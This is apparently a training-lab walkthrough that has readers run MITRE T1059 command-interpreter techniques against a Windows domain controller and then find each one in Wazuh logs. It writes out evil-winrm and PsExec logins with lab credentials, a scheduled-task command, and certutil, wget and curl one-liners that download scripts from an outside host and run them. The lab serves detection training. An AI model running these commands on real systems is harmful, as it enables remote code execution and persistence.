## **INTRODUCTION**

In this scenario, we will cover how to perform and detect Command and Scripting Interpreter techniques against a Windows target. The scenario is laid out in a format where you shall do the attacks and look for the logs in the SIEM.

> Adversaries may exploit command-line interfaces and scripting languages to execute commands and scripts on different platforms. This can include embedding commands in payloads, using interactive shells, or leveraging remote services for remote execution. Such abuse enables arbitrary command execution, often aiding in Initial Access or further exploitation.
> 
> Source: [_https://attack.mitre.org/techniques/T1059/_](https://attack.mitre.org/techniques/T1059/)

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM to receive reverse connections.

Browser-based access is provided via the web service for GUI and SSH service for web shell.

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP**|**Username**|**Password**|
|Kali|192.168.125.211|rangeadmin|password_CR1|
|Wazuh/ELK|192.168.125.50|||

For VPN access steps see the Rules section.

## **Accessing the SIEM (Security Event Logs)**

In this scenario, we shall be using Wazuh as a Security Information and Event Management (SIEM) utility and focusing on the Windows Event logs primarily to detect the attacks laid out from the Security Events logs.

Open the Kibana Service on the SIEM and click on the menu icon as shown below:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/f5fe2aaf_wazuh01.png)

Click on Wazuh as shown below:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/6eefdb2f_wazuh02.png)

Once the dashboard loads, click on the arrow as shown below to display the Wazuh modules:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/4e5bf2a5_wazuh03.png)

Click on Security Events:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/fa203176_wazuh04.png)

On the Security Events dashboard click on Events:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/add1f4b6_wazuh05.png)

We should be able to access the Event logs for our detection phase of each attack.

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/e07ddfea_wazuh06.png)

Since we shall be doing the attacks and looking for the logs immediately after execution, we can reduce the period to 15 minutes to lessen the number of logs. Click on the time range:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/851cea3c_wazuh07.png)

Change the period to 15 Minutes and click on Update:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/f8aec6cc_wazuh08.png)

We are now ready to proceed with the attacks.

## **T1059.001: PowerShell**

> Adversaries exploit PowerShell to execute code, gather information, run executables, and download files. They may use cmdlets like Start-Process and Invoke-Command (with admin rights for remote use) and can bypass powershell.exe through .NET and CLI interfaces. Tools such as Empire and PowerSploit aid in these activities.
> 
> Source: [_https://attack.mitre.org/techniques/T1059/001/_](https://attack.mitre.org/techniques/T1059/001/)

### Attack

Access the Kali Machine via RDP, open the terminal, and type the following command to connect to the WinRM port of the target (DC01):

```
evil-winrm -i 192.168.125.25 -u rangeadmin -p 'password_CR1'
```

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/01eb4ad8_1.png)

Once we have PowerShell access on the target we shall perform some enumeration commands to generate some logs.

From the shell we got on the Kali Machine, we shall perform process enumeration using the native PowerShell command **Get-Process**:

```
Get-Process
```

![](https://cdn.cyberranges.com/public/user/67349fb87f87733d2d7cc387/fe5b8d12_powershell-get-process.png)

### Detection

As the above attack uses the PowerShell Module to check the processes running on the workstation, we can look for "Module logging" for Windows PowerShell events. On the Security Events dashboard, we can filter for **Windows Event ID 4103** ("Module logging" for Windows PowerShell) on DC01. Ensure that **data.win.eventdata.payload** field is toggled.

```
agent.name: "dc01" and data.win.system.eventID: "4103"
```

![](https://cdn.cyberranges.com/public/user/67349fb87f87733d2d7cc387/085d8e90_wazuh-filter-get-process01.png)

We can see that the **Get-Process** command was executed to check for processes running on the Workstation.

![](https://cdn.cyberranges.com/public/user/67349fb87f87733d2d7cc387/d8f69692_wazuh-filter-get-process02.png)

We can go in and view the event system message field of the logs for more information:

![](https://cdn.cyberranges.com/public/user/67349fb87f87733d2d7cc387/a875c9ee_1.png)

We can also view full_log:

![](https://cdn.cyberranges.com/public/user/67349fb87f87733d2d7cc387/37bd6545_2.png)

## **T1059.003: Windows Command Shell**

> Adversaries may use the Windows command shell (cmd) to control systems, execute commands, or run batch files (.bat/.cmd) for repetitive tasks. This can be done locally or remotely via services like SSH. CMD is often leveraged to execute commands or interactively send input/output over command and control channels.
> 
> Source: [_https://attack.mitre.org/techniques/T1059/003/_](https://attack.mitre.org/techniques/T1059/003/)

Access the Kali Machine via RDP, open the terminal, and type the following command to connect to the target (DC01) via PsExec and execute a command to create a new scheduled task:

```
impacket-psexec rangeadmin:password_CR1@192.168.125.25
schtasks /create /sc daily /tn "UpdateGPO" /tr "C:\Windows\Temp\updategpo.bat"
```

![](https://cdn.cyberranges.com/public/user/67349fb87f87733d2d7cc387/d48f074b_cmd-schtasks.png)

It is important to note that when PsExec is used from the packet tools, it uploads a randomly generated binary; in my case, it is called **dPgXJKiK.exe**.

### Detection

As the above attack uses the inbuilt Windows utility called **schtasks** to create a new scheduled task on the workstation, we can look for Process Create events. On the Security Events dashboard, we can filter for **Windows Event ID 1** (Process Create Event) on DC01. Ensure that **data.win.eventdata.commandLine** field is toggled.

```
agent.name: "dc01" and data.win.system.eventID: "1"
```

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/d9198e39_wazuh01-02.png)

We can see that the **schtasks command** was used to create the scheduled task on the workstation and this is coming from **cmd.exe** that is spawned by the **dPgXJKiK.exe** that we got when we executed PsExec via impacket. (Note that the process IDs will defer in your instance but should still have a similar parent-child process relationship)

![](https://cdn.cyberranges.com/public/user/67349fb87f87733d2d7cc387/3ea25105_wazuh-filter-schtasks02.png)

We can go in and view the event system message field of the logs for more information:

![](https://cdn.cyberranges.com/public/user/67349fb87f87733d2d7cc387/9fa5308a_wazuh-filter-schtasks03.png)

## **T1059.005: Visual Basic**

> Adversaries may abuse Visual Basic (VB) for execution. VB is a programming language created by Microsoft with interoperability with many Windows technologies such as Component Object Model and the Native API through the Windows API. Although tagged as legacy with no planned future evolutions, VB is integrated and supported in the .NET Framework and cross-platform .NET Core.
> 
> Source: [_https://attack.mitre.org/techniques/T1059/005/_](https://attack.mitre.org/techniques/T1059/005/)

We can use the previously tested interpreters to chain actions like downloading and executing scripts using existing Windows utilities. In this section, we shall use the **wget** and **cscript** utilities to download a VBS script and execute it respectively. To achieve this we shall use the evil-winrm shell we had initially obtained when doing the PowerShell test, and run the following command:

```
wget http://smartape.net/evil.vbs -o $Env:TMP\evil.vbs; cscript $Env:TMP\evil.vbs
```

![](https://cdn.cyberranges.com/public/user/67349fb87f87733d2d7cc387/aee1165e_cscript-evilvbs.png)

When this script executes, it will execute **calc.exe** in a typical malware PoC fashion.

### Detection

On the Security Events dashboard, we can filter for **Windows Event ID 1 (Process Create Event)** on DC01. Ensure that **data.win.eventdata.commandLine** field is toggled.

```
agent.name: "dc01" and data.win.system.eventID: "1"
```

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/d9198e39_wazuh01-02.png)

We can see that the execution of **cscript** to execute the **evil.vbs** file will execute **calc.exe** and can be tracked by linking the parent and child processes as shown below (Note that the process IDs will defer in your instance but should still have a similar parent-child process relationship).

![](https://cdn.cyberranges.com/public/user/67349fb87f87733d2d7cc387/648c2f68_wazuh-filter-vbs02.png)

We can go in and view the event system message field of the logs for more information:

![](https://cdn.cyberranges.com/public/user/67349fb87f87733d2d7cc387/1ce16396_wazuh-filter-vbs03.png)

## **T1059.007: JavaScript**

> Adversaries may abuse various implementations of JavaScript for execution. JavaScript (JS) is a platform-independent scripting language (compiled just-in-time at runtime) commonly associated with scripts in webpages, though JS can be executed in runtime environments outside the browser.
> 
> Source: [_https://attack.mitre.org/techniques/T1059/007/_](https://attack.mitre.org/techniques/T1059/007/)

We can use the previously tested interpreters to chain actions like downloading and executing scripts using existing Windows utilities. In this section, we shall use the **certutil** and **wscript** utilities to download a JavaScript file and execute it respectively. To achieve this we shall use the PsExec shell we had initially obtained when doing the Windows Command Shell test, and run the following command::

```
certutil.exe -urlcache -split -f http://smartape.net/payload.js %tmp%\payload.js && wscript %tmp%\payload.js
```

![](https://cdn.cyberranges.com/public/user/67349fb87f87733d2d7cc387/ecf7cb53_wscript-payloadjs.png)

When this script executes, it will execute **calc.exe** in a typical malware PoC fashion.

### Detection

As the above attack uses cmd shell to execute the chain of commands, we can look for Process Create events. On the Security Events dashboard, we can filter for **Windows Event ID 1 (Process Create Event)** on DC01. Ensure that **data.win.eventdata.commandLine** field is toggled.

```
agent.name: "dc01" and data.win.system.eventID: "1"
```

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/d9198e39_wazuh01-02.png)

We can see that the execution of **wscript** to execute the **payload.js** file which in turn will execute **calc.exe** and can be tracked by linking the parent and child processes as shown below (Note that the process IDs will defer in your instance but should still have a similar parent-child process relationship).

![](https://cdn.cyberranges.com/public/user/67349fb87f87733d2d7cc387/3b05c309_wazuh-filter-js02.png)

We can go in and view the event system message field of the logs for more information:

![](https://cdn.cyberranges.com/public/user/67349fb87f87733d2d7cc387/ffa43b80_wazuh-filter-js03.png)

## **T1059.010: AutoHotKey and AutoIT**

> Adversaries may use AHK (.ahk) and AutoIT (.au3) scripts to execute malicious code on a victim's system. For example, adversaries have used for AHK to execute payloads and other modular malware such as keyloggers. Adversaries have also used custom AHK files containing embedded malware as Phishing payloads.
> 
> Source: [_https://attack.mitre.org/techniques/T1059/010/_](https://attack.mitre.org/techniques/T1059/010/)

We will run a chain of execution utilizing multiple interpreters we have used before to execute an AutoIT script that will execute **calc.exe**. The flow of the attack in this scenario leverages the one-line PowerShell command that will download and execute a batch script which then downloads a zip file containing the AutoIt3.exe and .au3 script that once extracted executes and pops calculator. To achieve this we shall use the evil-winrm shell we had initially obtained when doing the PowerShell test, and run the following command:

```
curl http://smartape.net/pop.bat -o $Env:PUBLIC\pop.bat; C:\Users\Public\pop.bat
```

![](https://cdn.cyberranges.com/public/user/67349fb87f87733d2d7cc387/7da2f152_autoit-calc.png)

When this script executes, it will execute **calc.exe** in a typical malware PoC fashion.

### Detection

As the above attack uses cmd shell to execute the chain of commands, we can look for Process Create events. On the Security Events dashboard, we can filter for **Windows Event ID 1 (Process Create Event)** on DC01. Ensure that **data.win.eventdata.commandLine** field is toggled.

```
agent.name: "dc01" and data.win.system.eventID: "1"
```

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/d9198e39_wazuh01-02.png)

We can see **cmd.exe** executing the batch file called **pop.bat** that executes PowerShell to download the **au3-pop.zip** file and extract it then uses the **autoit3.exe** it contained to execute the **pop.au3** script wich then spawn **calc.exe** (We can monitor this by correlating the parent-child processes bearing in mind that your instance may have different values for the Process IDs).

![](https://cdn.cyberranges.com/public/user/67349fb87f87733d2d7cc387/d329c2e7_wazuh-filter-autoit02-1.png)

We can further filter for the use of the **autoit3.exe** binary with the following filter:

```
agent.name: "dc01" and data.win.system.eventID: "1" and *autoit3.exe*
```

![](https://cdn.cyberranges.com/public/user/67349fb87f87733d2d7cc387/0d5883c3_wazuh-filter-autoit03.png)

This gives us a more focused result based on executing the **autoit3.exe** binary (Note that the process IDs will defer in your instance but should still have a similar parent-child process relationship).

![](https://cdn.cyberranges.com/public/user/67349fb87f87733d2d7cc387/63d4b2ec_wazuh-filter-autoit04.png)

We can go in and view the event system message field of the logs and see the ParentCommandLine value indicating the execution of the **pop.bat** file that eventually triggers **autoit3.exe** to execute the **pop.au3** script:

![](https://cdn.cyberranges.com/public/user/67349fb87f87733d2d7cc387/85791dc4_wazuh-filter-autoit05.png)

## **CONCLUSION**

This concludes this scenario, which examines how attackers perform some Command and Scripting Interpreter techniques and how one can detect them.